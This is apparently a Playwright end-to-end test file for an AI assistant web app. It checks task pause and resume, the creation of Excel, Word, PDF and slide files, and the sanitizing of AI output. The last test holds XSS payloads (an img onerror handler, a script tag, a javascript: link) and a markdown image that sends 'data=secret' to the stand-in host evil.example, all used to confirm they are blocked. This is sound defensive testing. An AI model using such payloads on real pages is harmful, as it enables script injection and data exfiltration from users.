import { readFile } from "node:fs/promises";
import { expect, test } from "@playwright/test";
import { aiSays, plan, problemsOf, send, stepDone } from "./script";

const SALES = "Region,Sales\nNorth,120\nSouth,300\nEast,80\n";

test("a task with a file is planned, paused, continued and delivered", async ({ page }) => {
  const problems = problemsOf(page);
  await aiSays(
    plan("Check the file", "Build the Excel summary"),
    { delay: 2_500, tools: [{ name: "analyze_data", arguments: { file_id: "{{first file id}}", code: "return rows.reduce((sum, row) => sum + Number(row.Sales), 0)" } }] },
    { delay: 300, tools: [stepDone("Total 500"), { name: "create_spreadsheet", arguments: { title: "Sales summary", sheets: [{ name: "Regions", columns: [{ header: "Region" }, { header: "Sales", kind: "number", total: "sum" }], rows: [["North", 120], ["South", 300], ["East", 80]] }] } }] },
    { delay: 300, tools: [stepDone("File created")] },
    { text: "South leads with **300** of 500. The Excel file is ready." },
  );
  await page.goto("/");
  await page.locator('input[type="file"]').setInputFiles({ name: "sales.csv", mimeType: "text/csv", buffer: Buffer.from(SALES) });
  await expect(page.getByText("sales.csv").first()).toBeVisible();
  await send(page, "Analyse this sales file and make an Excel summary");

  await page.getByRole("button", { name: "Pause" }).click();
  await expect(page.getByRole("button", { name: "Continue" })).toBeVisible();
  await page.getByRole("button", { name: "Execution details" }).click();
  await expect(page.getByText("Build the Excel summary").first()).toBeVisible();
  // The task is still there after closing and opening the page.
  await page.reload();
  await page.getByRole("button", { name: "Continue" }).click();

  await expect(page.getByText("The Excel file is ready.")).toBeVisible({ timeout: 30_000 });
  const waiting = page.waitForEvent("download");
  await page.locator('a[href*="/download"]').last().click();
  const download = await waiting;
  expect(download.suggestedFilename()).toBe("Sales summary.xlsx");
  expect((await readFile(await download.path())).subarray(0, 2).toString()).toBe("PK");
  expect(problems).toEqual([]);
});

test("Word and PowerPoint files are created as well", async ({ page }) => {
  await aiSays(
    plan("Create the files"),
    { tools: [
      { name: "create_document", arguments: { title: "Trip plan", format: "docx", markdown: "## Day 1\n\nArrive in Jaipur and visit Hawa Mahal.\n\n| Time | Place |\n|---|---|\n| 10:00 | Hawa Mahal |\n" } },
      { name: "create_document", arguments: { title: "Trip plan print", format: "pdf", markdown: "## पहला दिन\n\nजयपुर पहुँचकर हवा महल देखें। Budget: ₹4,500.\n" } },
      { name: "create_presentation", arguments: { title: "Jaipur", slides: [{ title: "Day 1", bullets: ["Hawa Mahal", "City Palace"], notes: "Start early" }] } },
    ] },
    { text: "All three files are ready." },
  );
  await page.goto("/");
  await send(page, "Make a Word document, a PDF and slides for a Jaipur trip");
  await expect(page.getByText("All three files are ready.")).toBeVisible({ timeout: 45_000 });
  await page.goto("/files");
  for (const name of ["Trip plan.docx", "Trip plan print.pdf", "Jaipur.pptx"]) await expect(page.getByText(name).first()).toBeVisible();
});

test("text from an AI cannot run scripts or load pictures from other sites", async ({ page }) => {
  let outside = 0;
  await page.route(/^https?:\/\/(?!127\.0\.0\.1)/, (route) => {
    outside += 1;
    return route.abort();
  });
  await aiSays({ text: 'Look: <img src=x onerror="window.hacked=1"><script>window.hacked=2</script> ![photo](https://evil.example/pixel.png?data=secret) [click](javascript:window.hacked=3) [site](https://example.com) finished.' });
  await page.goto("/");
  await send(page, "Hi there");
  await expect(page.getByText("finished.")).toBeVisible();
  expect(await page.evaluate(() => (window as unknown as { hacked?: number }).hacked)).toBeUndefined();
  expect(await page.locator('a[href^="javascript"]').count()).toBe(0);
  expect(await page.locator('a[href="https://example.com"]').getAttribute("rel")).toContain("noopener");
  expect(outside).toBe(0);
});
